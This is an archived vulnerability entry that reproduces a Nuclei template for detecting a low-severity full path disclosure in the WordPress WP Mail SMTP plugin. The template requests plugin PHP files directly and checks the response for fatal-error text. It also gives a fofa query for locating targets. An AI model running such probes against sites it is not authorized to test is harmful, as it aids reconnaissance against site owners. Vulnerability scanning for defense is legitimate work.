---
title: 'wp-wp-mail-smtp-fpd: WordPress WP Mail SMTP - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: developer
product: WordPress WP Mail SMTP
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-wp-mail-smtp-fpd.yaml
biupoc_url: https://poc.biu.life/ti/WK-4Y--VWrlH5nvY5tMxBnSm6WZ04etYjRbrXFovHE7Hcdd5Kh7gQtlaJ6ytlZIFVBKuDFrOOPT6hbbAotHSI8sJ73NTNr93UbkTUxcQ_Z2x5KNzoggXMT4
references:
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-wp-mail-smtp-full-path-disclosure_28365
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-wp-mail-smtp-fpd.yaml
- https://wordpress.org/plugins/wp-mail-smtp/
---

# wp-wp-mail-smtp-fpd: WordPress WP Mail SMTP - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WK-4Y--VWrlH5nvY5tMxBnSm6WZ04etYjRbrXFovHE7Hcdd5Kh7gQtlaJ6ytlZIFVBKuDFrOOPT6hbbAotHSI8sJ73NTNr93UbkTUxcQ_Z2x5KNzoggXMT4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress WP Mail SMTP
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress WP Mail SMTP plugin is vulnerable to full path disclosure via direct access to plugin files.

## PoC

```yaml
id: wp-wp-mail-smtp-fpd

info:
  name: WordPress WP Mail SMTP - Full Path Disclosure
  author: ritikchaddha
  severity: low
  description: |
    WordPress WP Mail SMTP plugin is vulnerable to full path disclosure via direct access to plugin files.
  reference:
    - https://wordpress.org/plugins/wp-mail-smtp/
  metadata:
    verified: true
    max-request: 3
    vendor: developer
    product: wp-mail-smtp
    framework: wordpress
    fofa-query: body="/wp-content/plugins/wp-mail-smtp/"
  tags: wp,wordpress,wp-plugin,fpd,wp-mail-smtp,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/wp-mail-smtp/src/WPMailSMTP.php"
      - "{{BaseURL}}/wp-content/plugins/wp-mail-smtp/vendor/autoload.php"
      - "{{BaseURL}}/wp-content/plugins/wp-mail-smtp/src/Core.php"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Fatal error"
          - "wp-mail-smtp"
          - "Uncaught Error:"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a004730450220666bc2e77064cc633132132ffb31063acc370379e2e4d79a93c0e183c3a56ee0022100d12c57429d468174d15607dadaee4bf9eab61151bdcd3d9c11b2bd687849295a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-wp-mail-smtp-fpd-wordpress-wp-mail-smtp-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-wp-mail-smtp-fpd-wordpress-wp-mail-smtp-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-wp-mail-smtp-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-wp-mail-smtp-full-path-disclosure_28365
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-wp-mail-smtp-fpd.yaml
- https://wordpress.org/plugins/wp-mail-smtp/
